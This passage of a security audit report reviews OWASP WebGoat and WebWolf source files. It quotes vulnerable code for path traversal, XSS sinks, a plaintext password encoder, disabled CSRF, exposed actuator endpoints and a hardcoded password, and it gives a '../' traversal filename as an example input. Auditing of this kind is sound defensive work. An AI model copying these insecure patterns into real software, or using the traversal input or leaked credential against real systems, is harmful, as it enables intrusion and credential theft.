- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
  } catch (Exception e) {
    error = ExceptionUtils.getStackTrace(e);
  }
  return failed(this).output(error).build();
```
- **Explanation**: The exception's full stack trace (including internal class names, packages, file paths, and library versions) is captured and returned to the caller in the `failed(...).output(error)` response. An unauthenticated client can use this to map the server-side stack, versions, and layout, making further attacks (including exploiting the intentional XXE in this lesson) more reliable. In a production-like setting, only a generic error message should be returned and the stack trace logged server-side.

Other observations: the endpoint parses untrusted `@RequestBody` XML and feeds it into the cache before validation, which is the premise of the XXE training lesson; the actual XML parser behavior (whether external entities/DTDs are enabled) lives in `CommentsCache`, which is not shown, so no definitive insecure-XML finding can be made from this file alone.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via unsanitized original filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is attacker-controlled and is used directly as the destination path component. A filename such as `../../../../etc/target` (or containing `../` segments) causes `resolve()` to place the uploaded file outside the intended per-user directory. An unauthenticated-to-authenticated attacker can write arbitrary files anywhere the application process has write access — e.g., overwriting application configuration, web-accessible files, or other users' files — and `Files.deleteIfExists` additionally allows arbitrary file deletion of writable files. This also enables authenticated users to overwrite other users' files.

### [MEDIUM] Path traversal in username-derived directory and file listing link
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:106`
- **CWE**: CWE-22
- **Evidence**:
```java
File destinationDir = new File(fileLocation, username);
...
String link = String.format("files/%s/%s", username, file.getName());
```
and
```java
var destinationDir = new File(fileLocation, username);
```
- **Explanation**: The username from the authentication object is concatenated directly into the directory path without normalization. If the authenticated principal name contains path separators or `..` segments, `new File(fileLocation, username)` can resolve outside `fileLocation`, causing both listing and upload operations to target attacker-chosen directories. The generated `link` is then used in the view, and combined with any downstream URL handling it can leak or expose paths outside the intended upload directory.

### [LOW] Unauthenticated file listing fallback exposes empty/shared state
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:105`
- **CWE**: CWE-284
- **Evidence**:
```java
String username = (null != authentication) ? authentication.getName() : "anonymous";
```
- **Explanation**: If authentication is absent, the listing defaults to the `"anonymous"` directory. Whether this is directly exploitable depends on whether anonymous sessions are permitted, but any unauthenticated request is served a file listing view derived from a shared, predictable directory rather than being denied outright. The upload endpoint (`/fileupload`) dereferences `authentication.getName()` without a null check, indicating an inconsistent access-control posture between the two endpoints.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [CRITICAL] Plaintext password storage and comparison (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-327 / CWE-798
- **Evidence**:
```
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: With the NoOp encoder, passwords are stored and compared in cleartext. Any attacker who obtains the user store (or can read passwords via any leak/tampering) obtains usable plaintext credentials, and login bypasses are trivial. This undermines the entire authentication scheme that protects the rest of the application.

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF means any authenticated user's session cookie is sent with cross-site requests, allowing any malicious page to trigger state-changing actions (e.g., uploads, requests) on behalf of the victim without their consent.

### [HIGH] Unauthenticated POST endpoints (`/files`, `/requests`)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Any unauthenticated attacker can POST to `/files` and `/requests`. Combined with the `/fileupload/**` GET permit-all and the unauthenticated file-handling paths, this allows arbitrary unauthenticated state-changing operations (file uploads/request creation), which can lead to malicious file uploads or server-side abuse.

### [MEDIUM] Unauthenticated GET access to file upload/listing endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-43`
- **CWE**: CWE-284
- **Evidence**:
```
                auth.requestMatchers(
                        HttpMethod.GET,
                        "/fileupload/**",
                        "/files/**",
                        "/landing/**",
                        "/PasswordReset/**")
                    .permitAll();
```
- **Explanation**: Unauthenticated users can enumerate and interact with `/files/**` and `/fileupload/**`, potentially exposing files and upload functionality to anyone. `/PasswordReset/**` being public also weakens the password-reset flow.

### [LOW] OAuth2 login default success URL not restricted beyond `/home`
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:57-60`
- **CWE**: CWE-601 (Open Redirect, potential)
- **Evidence**:
```
          .oauth2Login(
              oidc -> {
                oidc.defaultSuccessUrl("/home");
              })
```
- **Explanation**: Only a default success target is configured (`/home`) without explicit validation of post-login redirect targets; dependent on the OAuth2 provider, redirect-based flows may be abusable. This is lower confidence than the other findings and secondary to the hardcoded `/home` destination.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Management `env`/`configprops` endpoints exposed with secrets
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` endpoint serializes the full Spring environment (properties, system properties and environment variables), and `configprops` exposes property values. Combined with the defaults in this file (e.g. `server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}` and `spring.security.oauth2.client.registration.github.client-secret=...`, line 85), any caller able to reach the management interface can retrieve the keystore password, OAuth client secret and other credentials/configuration, directly defeating the secret handling elsewhere in the file.

### [MEDIUM] Explicit stacktrace inclusion for errors
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Setting the error page to include the full stack trace on every error leaks internal class names, package structure, file paths and framework internals to any user triggering an error, aiding attackers in crafting further exploits against the application.

### [MEDIUM] Hardcoded default SSL keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: If the `WEBGOAT_KEYSTORE_PASSWORD` environment variable is not set, the keystore falls back to the publicly known password `password`. An attacker who can obtain the bundled default keystore (`classpath:goatkeystore.pkcs12`, line 13) can decrypt the TLS private key/material, undermining the entire SSL configuration.

### [LOW] Health endpoint with full details
- **File**: `src/main/resources/application-webgoat.properties:81`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
```
- **Explanation**: `show-details=always` returns the detailed health payload (including database/component status) to anyone who can reach the endpoint, disclosing internal infrastructure state.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password is embedded in JavaScript shipped to every client. Anyone can read it from the page source, so the credential is effectively public and can be replayed to authenticate as the user. It should never be sent to or stored in client-side code; authentication credentials must remain server-side.

### [MEDIUM] Session tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-522 (Insufficiently Protected Credentials)
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are persisted in `localStorage`, which is readable by any JavaScript running on the origin. A single XSS (or any injected script) can exfiltrate both tokens and be used to hijack the session, including obtaining new access tokens via the refresh token. Tokens should be kept in memory or in a short-lived, HttpOnly/SameSite cookie rather than localStorage.

Note: the `newToken()` function also references undefined `apiToken`/`refreshToken` and reads `refreshToken` instead of `refresh_token`, but those are functional bugs rather than exploitable security issues; not reported.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] Unsanitized server response/attack output rendered as HTML (XSS)
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171`
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The `feedback` and `output` values are returned from the server in the response to an attack form submission and are injected directly via jQuery `.html()`. The `removeSlashesFromJSON` helper only strips backslash escapes and does no sanitization, and `polyglot.t()` does not escape HTML. Any HTML/JavaScript embedded in the server-returned output (e.g., attack output reflecting attacker-controlled input, or a malicious/compromised endpoint response) is executed in the page in the application context, giving script execution in the lesson view.

### [MEDIUM] Lesson content inserted via `.html()` without sanitization
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```
render: function () {
    this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The `content` taken from the Backbone model is rendered directly into the DOM via `.html()` with no sanitization. If the model content is influenced by untrusted data or a malicious/compromised backend, arbitrary markup/script is injected into the page. (Lower severity because lesson content is intended to be trusted, but the sink itself is unsanitized.)
